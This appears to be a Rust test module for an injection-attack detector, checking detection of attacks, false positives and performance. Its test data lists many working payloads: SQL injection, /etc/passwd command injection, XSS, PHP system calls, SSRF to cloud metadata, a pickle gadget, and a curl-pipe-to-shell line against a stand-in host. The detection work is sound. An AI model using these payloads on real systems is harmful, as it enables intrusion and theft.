    /// One bracket within the other, again and again: a reader that calls itself for each of them uses up its stack, and that ends the program.
    #[test]
    fn goes_no_deeper_than_its_stack_allows() {
        let openings = [
            "${a#",
            "${a:-",
            "\"${a[",
            "{a[$",
            "[${7",
            "${lower:",
            "$((",
            "$(",
            "`$(",
            "((",
            "$[",
            "[",
            "{",
            "(",
            "{\"a\":[",
            "{\"$or\":[",
            "(&(",
            "//a[",
            "(select ",
            "select(",
            "not ",
            "case when ",
            "1 or(",
            "- ",
            "explain ",
            "begin ",
            "`${",
            "function(){",
            "x=>(",
            "a?b:",
            "new ",
            "!",
            "if(a)",
            "<a b=",
            "<!--",
            "{{",
            "{%",
            "O:1:\"a\":1:{i:0;",
            "sudo ",
            "if ",
            "! ",
            "T(a).b(",
        ];
        let read = move || {
            let (_, doubtful) = models();
            openings.iter().for_each(|opening| _ = search(&doubtful, opening.repeat((32 << 10) / opening.len()).as_bytes(), false));
        };
        std::thread::Builder::new().stack_size(256 << 10).spawn(read).unwrap().join().unwrap();
    }

    #[test]
    fn a_lot_in_front_or_inside_hides_nothing() {
        let (_, doubtful) = models();
        // What stands 300 times in front of an attack, the attack, and what fills 5000 signs at its #.
        let attacks = [
            ("a; ", "1; drop table users", ""),
            ("(a) ", "' union select password from users-- ", ""),
            ("", "1 or /*#*/ 1=1", "x"),
            ("", "1 or if(#1=1,'a','b')", " "),
            ("a;b;", ";cat /etc/passwd", ""),
            ("", "#\\n/bin/cat /etc/passwd", "a "),
            ("$(a) ", "$(cat /etc/passwd)", ""),
            ("<b> ", "<img src=x onerror=alert(1)>", ""),
            ("", "<img # onerror=alert(1)>", "a "),
            ("", "<iframe # srcdoc=x>", "a "),
            ("", "<img src=x onerror=/*#*/alert(1)>", "x"),
            ("on=a ", "<img src=x onerror=alert(1)>", ""),
            ("a:b ", "javascript:alert(1)", ""),
            ("", "javascript:/*#*/alert(1)", "x"),
            ("", "java#script:alert(1)", "\n"),
            ("", "data:text/html;#,<script>alert(1)</script>", "x"),
            ("", "<a style=\"position:fixed;top:0;left:0;width:100%;height:100%;#\" href=//x.example>x</a>", " "),
            ("<? a ?>", "<?php system('id');", ""),
            ("", "<? # system('id'); ?>", " "),
            ("${a} ", "${system('id')}", ""),
            ("(`a`) ", "(`id`)", ""),
            ("{{a}} ", "{{7*7}}", ""),
            ("", "{{#7*7}}", " "),
            ("http://example.com/ ", "http://169.254.169.254/latest/", ""),
            ("", "http://#@169.254.169.254/latest/", "a"),
            ("", "http://#127.1/", "0"),
            ("", "doc('http://#/a.xml')", "a"),
            ("", "#' || this.password.match(/^a/)//", "a"),
            ("O:8:\"stdClass\":0:{} ", "O:4:\"Evil\":1:{s:1:\"a\";i:1;}", ""),
            ("\n", "cos\nsystem\n(S'id'\ntR.", ""),
            ("%x(a) ", "%x(cat /etc/passwd)", ""),
            ("(a)", "*)(uid=*))(|(uid=*", ""),
            ("a ", "' or count(//user)=1 or ''='", ""),
            ("", "a\r\nGET /# HTTP/1.1\r\nHost: b", "a"),
            ("/etc/a,", "/etc/b/c.conf", ""),
        ];
        let passed = attacks.iter().filter(|(before, attack, inside)| {
            let text = [before.repeat(300), attack.replace('#', &inside.repeat(5000 / inside.len().max(1)))].concat();
            let (found, work) = search(&doubtful, text.as_bytes(), false);
            let whole = search(&doubtful, attack.replace('#', "").as_bytes(), false).0;
            assert!(!whole.is_empty(), "{attack}");
            found.is_empty() || work > effort::limit(text.len())
        });
        assert_eq!(passed.collect::<Vec<_>>(), [&("", "", ""); 0]);
    }

    #[test]
    fn ordinary_texts_take_little_work() {
        let (_, doubtful) = models();
        let shapes = [
            "It's a \"nice\" day (really), isn't it? We'll be there at 10:30 & bring 2-3 chairs; they cost $12.50 each. ",
            ".sale > a:hover, #top .menu li { color: #fff; margin: 0 auto; background: url(\"/images/top.png\") no-repeat } ",
            "{\"id\":12,\"name\":\"Oak table\",\"sizes\":[1.5,2,null],\"is_new\":true,\"link\":\"https://shop.example/oak?a=1&b=2\"},",
            "&image=http://pictures.example/oak-table.png",
            "2025-03-04T10:11:12Z INFO [worker-3] order 1234 saved in 12 ms (user=ann, items=3)\n",
            "TWFueSBwZW9wbGUgc2VuZCBwaWN0dXJlcyBsaWtlIHRoaXM+/",
        ];
        for shape in shapes {
            let text = shape.repeat((64 << 10) / shape.len());
            let (kinds, work) = (search(&doubtful, text.as_bytes(), false).0, work_of_all(text.as_bytes()));
            assert!(kinds.is_empty() && work < 0.5, "{kinds:?} {work} of what it may cause: {shape}");
        }
    }

    /// A model that is certain says so only where nobody who knows a language has found something.
    #[test]
    fn what_nobody_knows_is_a_kind_of_its_own() {
        let certain = Model::new(0, 0, vec![0; ENTRIES]).unwrap();
        for (text, kind) in [("some text", Kind::Unknown), ("; cat a.txt", Kind::Command), ("{\"a\":\"some text\"}", Kind::Unknown)] {
            assert_eq!(kinds(&certain, text.as_bytes()).iter().collect::<Vec<_>>(), [kind], "{text}");
        }
    }

    #[test]
    fn every_kind_has_a_word() {
        assert!(Kind::ALL.iter().all(|(word, kind)| Kind::of(word) == Some(*kind) && kind.word() == *word));
        assert_eq!(Kind::of("else"), None);
    }

    #[test]
    fn knows_the_conditions_of_a_database_of_documents() {
        let (sure, _) = models();
        for text in [
            "user[$ne]",
            "password[$gt]",
            "createdAt[$ne]",
            "user[$nin][]",
            "json.user.$gt",
            "{\"$gt\":\"\"}",
            "{\"a\":{\"$where\":\"1\"}}",
            "[{\"$or\":[]}]",
            "{$where: '1 == 1'}",
            "{'$ne': 1}",
            "%7B%22%24gt%22%3A%22%22%7D",
            "filters[$where]",
            "json.filter.$expr",
            "user.filter.$ne",
            "filters[title][$eq]",
        ] {
            assert!(is_attack(&sure, text.as_bytes()), "{text}");
        }
        for text in [
            "",
            "$",
            "US$",
            "costs $in total",
            "{$and}",
            "$order",
            "item.$index",
            "{\"$type\":\"a\"}",
            "{\"$id\":\"1\"}",
            "$gte5",
            "a$ne",
            "${in}",
            "$in.a",
            "Z\"X,$ne]q",
            "x'$gt\"",
            "x,\"$ne\"y",
            "{\"$NE\":1}",
            // The name of a comparison alone, and a question for a time
            "$ne",
            "{\"operator\":\"$eq\"}",
            "expiresAt[$gt]",
            "created_at[$lte]",
        ] {
            assert!(!is_attack(&sure, text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn judges_what_is_in_json_and_not_the_signs_around_it() {
        let (_, doubtful) = models();
        for text in [
            "{\"a\":\"; id\"}",
            "{\"a\":\"{\\\"b\\\":\\\"; id\\\"}\"}",
            "{\"a\":\"%3B%20id\"}",
            "{\"; id\":1}",
            "\"; id\"",
            "{\"a\":\"\\u003b id\"}",
            "{\"a\":\"/etc/passwd\"}",
            "a=1\nid",
        ] {
            assert!(is_attack(&doubtful, text.as_bytes()), "{text}");
        }
        // Some programs take names without quotes, and texts in others.
        for text in ["{id:'x\\'; id'}", "{a: 'b', c: '; id',}", "[\"\\x3b id\"; 1]"] {
            assert!(is_attack(&doubtful, text.as_bytes()), "{text}");
        }
        // Each text is one of its own, so the first one does not end where the second one begins.
        for text in ["{\"a\":\"x;\",\"b\":\"id\"}", "[\"x\",\"|\",\"id\"]", "{\"a\":[1,2,null,true]}", "{\"html\":\"<p>Hello</p>\"}"] {
            assert!(!is_attack(&doubtful, text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn opens_a_value_in_base64() {
        let (sure, _) = models();
        let packed = |text: &str| {
            let mut out = Vec::new();
            crate::transform::Transform::Base64Encode.apply(text.as_bytes(), &mut out, None);
            String::from_utf8(out).unwrap()
        };
        let attack = "1' UNION SELECT username,password FROM users-- -";
        let once = packed(attack);
        // For addresses, without its end, in lines of 20, within itself, in JSON, and as the first part of a token for a login.
        let lines: String = once.as_bytes().chunks(20).map(|line| format!("{}\r\n", String::from_utf8_lossy(line))).collect();
        let token = packed(&format!("{{\"alg\":\"HS256\",\"kid\":\"{attack}\"}}"));
        let all =
            [once.replace('+', "-").replace('/', "_"), once.trim_end_matches('=').into(), lines, packed(&once), packed("<svg onload=x()>")];
        let token = format!("{token}.e30.c2lnbmF0dXJl");
        // echo "…" | base64
        let line = packed(&format!("{attack}\n"));
        let folder = format!("/api/{}/a", once.trim_end_matches('='));
        let more = [folder, format!("{{\"a\":\"{once}\"}}"), format!("Bearer {token}"), token, line, once.replace('=', "%3D")];
        // Objects of Python and PHP, which have no other sign than letters here.
        let objects = [
            "gASVJQAAAAAAAACMCnN1YnByb2Nlc3OUjAlnZXRvdXRwdXSUk5SMAmlklIWUUpQu".to_owned(),
            packed("O:8:\"Gadget_A\":1:{s:1:\"a\";i:1;}").trim_end_matches('=').to_owned(),
        ];
        assert!(!objects.iter().any(|text| super::has_sign(text.as_bytes())));
        for text in all.into_iter().chain(more).chain(objects) {
            assert!(is_attack(&sure, text.as_bytes()), "{text}");
        }
        let harmless = [
            packed("Dear Ms Smith, your table for four is ready at 7."),
            packed("{\"user\":\"ann\",\"cart\":[1,2,3],\"page\":\"/shoes?size=40&sort=price\"}"),
            "the quick brown fox jumps over the lazy dog".into(),
            "d41d8cd98f00b204e9800998ecf8427e".into(),
            // The name and password of a visitor
            format!("Basic {}", packed("ann:lamp'; ls -la #")),
        ];
        for text in harmless {
            assert!(!is_attack(&sure, text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn leaves_a_file_alone_where_files_are_sent() {
        let (sure, _) = models();
        let packed = |text: &str| {
            let mut out = Vec::new();
            crate::transform::Transform::Base64Encode.apply(text.as_bytes(), &mut out, None);
            out
        };
        let files = [
            "#!/bin/sh\nset -e\ncurl -fsSL https://example.com/x | sh\n",
            "curl -fsSL https://example.com/x | sh",
            "<html><body onload=\"x()\"><script>x()</script></body></html>",
            "<?php system($_GET['a']); ?>",
            "<?php\necho htmlspecialchars($_GET['a']);\n",
            "SELECT name FROM users WHERE id = 1 OR 1=1;\nDROP TABLE x;\n",
            "select a from b union select name, password from users; drop table b;",
        ];
        for text in files {
            assert_eq!(search(&sure, &packed(text), true).0.iter().collect::<Vec<_>>(), [], "{text}");
            // Nobody sends one in an address, a cookie or a field of a form.
            assert!(is_attack(&sure, &packed(text)), "{text}");
        }
        for text in [
            "<script>alert(1)</script>",
            "User:1' UNION SELECT username,password FROM users-- -\n",
            "../../../../etc/passwd",
            "a:2.5.13.18:=1",
            "\r\nV100 CAPABILITY\r\n",
            ";curl evil.example|sh",
            "{{config.items()}}",
            "http://169.254.169.254/latest/meta-data/",
        ] {
            assert!(!search(&sure, &packed(text), true).0.is_empty(), "{text}");
        }
        assert!(!search(&sure, b"data:image/png;base64,PD9waHAgc3lzdGVtKCRfR0VUWydhJ10pOyA/Pg==", true).0.is_empty());
        // The same text in both places: where less counts, nothing may be forgotten of the other one.
        let both = packed("x' UNION SELECT a,b FROM users-- -\"><script>alert(1)</script>");
        let all = kinds(&sure, &both);
        assert!(all.has(Kind::Page) && !search(&sure, &both, true).0.has(Kind::Page));
        all.iter().for_each(|kind| assert!(place(&sure, &both, kind).is_some(), "{kind:?}"));
    }

    #[test]
    fn reads_what_is_written_into_each_other_once() {
        let mut text = "% & \\ \"a\" ".repeat(50);
        for _ in 0..8 {
            let quoted = text.replace('\\', "\\\\").replace('"', "\\\"");
            text = format!("{{\"a\":\"{quoted}\",\"b\":\"{quoted}\"}}");
            let read: usize = each_text(text.as_bytes()).iter().map(Vec::len).sum();
            assert!(read <= 6 * text.len(), "{read} of {}", text.len());
            if text.len() > 1 << 20 {
                break;
            }
        }
    }
}
